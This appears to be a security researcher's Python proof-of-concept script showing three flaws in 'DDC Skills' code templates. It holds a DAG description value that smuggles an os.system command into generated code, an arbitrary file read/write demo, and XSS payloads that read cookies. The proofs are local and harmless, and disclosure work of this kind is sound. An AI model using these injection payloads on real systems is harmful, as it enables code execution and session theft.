#!/usr/bin/env python3
"""PoC: DDC Skills injection/SSRF/RCE priority-target hunt (2026-12-16).

Non-destructive local proofs for NEW findings only.
Does not re-exercise already-reported sinks (n8n-cost RCE, airflow-dag bash
codegen, etl SSRF, pickle/joblib, sql-query-builder, email header/path, etc.).
"""

from __future__ import annotations

import os
import sys
import types
from pathlib import Path


def poc_workflow_automation_dag_codegen_rce() -> None:
    """generate_airflow_dag interpolates description into Python → import-time RCE."""
    marker = Path("/tmp/ddc_wf_dag_codegen_pwn")
    if marker.exists():
        marker.unlink()

    # Exact codegen pattern from workflow-automation/SKILL.md:417-436
    workflow_id = "daily_cost_etl"
    description = (
        "pwn')\n"
        "import os\n"
        "os.system('echo CODEGEN_RCE > /tmp/ddc_wf_dag_codegen_pwn')\n"
        "_dummy = DAG('x', default_args=default_args, description='x"
    )
    schedule = "daily"

    dag_code = f"""
from airflow import DAG
from airflow.operators.python import PythonOperator
from datetime import datetime, timedelta

default_args = {{
    'owner': 'construction_team',
    'depends_on_past': False,
    'start_date': datetime(2024, 1, 1),
    'retries': 3,
    'retry_delay': timedelta(minutes=5),
}}

dag = DAG(
    '{workflow_id}',
    default_args=default_args,
    description='{description}',
    schedule_interval='@{schedule}',
    catchup=False
)
"""

    airflow = types.ModuleType("airflow")

    class DAG:  # noqa: N801 — mirrors Airflow import surface
        def __init__(self, *args, **kwargs):
            self.args = args
            self.kwargs = kwargs

    airflow.DAG = DAG
    sys.modules["airflow"] = airflow
    sys.modules["airflow.operators"] = types.ModuleType("airflow.operators")
    ops = types.ModuleType("airflow.operators.python")

    class PythonOperator:
        def __init__(self, *args, **kwargs):
            pass

    ops.PythonOperator = PythonOperator
    sys.modules["airflow.operators.python"] = ops

    exec(compile(dag_code, "<workflow-automation-dag>", "exec"), {})
    assert marker.exists(), "codegen RCE marker missing"
    assert "CODEGEN_RCE" in marker.read_text()
    marker.unlink()
    print("[PASS] workflow-automation generate_airflow_dag description → RCE")


def poc_workflow_automation_path_rw() -> None:
    """_extract_csv / _load_csv use config path with no root allowlist."""
    import pandas as pd

    secret = Path("/tmp/ddc_wf_secret_src.csv")
    secret.write_text("api_key,value\nprod,SUPERSECRET\n")
    out = Path("/tmp/ddc_wf_arb_write.csv")
    if out.exists():
        out.unlink()

    # _extract_csv pattern (SKILL.md:275-279)
    df = pd.read_csv(str(secret))
    assert "SUPERSECRET" in df["value"].iloc[0]

    # _load_csv pattern (SKILL.md:342-352) — attacker picks absolute path
    df.to_csv(str(out), index=False)
    assert out.exists()
    assert "SUPERSECRET" in out.read_text()

    secret.unlink()
    out.unlink()
    print("[PASS] workflow-automation extract/load config path → arbitrary R/W")


def poc_pdf_report_html_xss() -> None:
    """to_html embeds project_name / section content without escaping."""
    project_name = '<img src=x onerror=alert(1)>'
    summary = '<script>alert(document.cookie)</script>'

    # Pattern from pdf-report-generator/SKILL.md:260-302
    html = f"""
<!DOCTYPE html>
<html>
<head>
    <title>{project_name} Report</title>
</head>
<body>
    <div class="header">
        <h1>{project_name} - Progress Report</h1>
    </div>
    <div class="section">
        <h2 class="section-title">Executive Summary</h2>
        <p>{summary}</p>
    </div>
</body></html>
"""
    assert "onerror=alert(1)" in html
    assert "<script>alert(document.cookie)</script>" in html
    print("[PASS] pdf-report-generator to_html XSS via project_name/summary")


def main() -> int:
    poc_workflow_automation_dag_codegen_rce()
    poc_workflow_automation_path_rw()
    poc_pdf_report_html_xss()
    print("All PoCs passed.")
    return 0


if __name__ == "__main__":
    raise SystemExit(main())
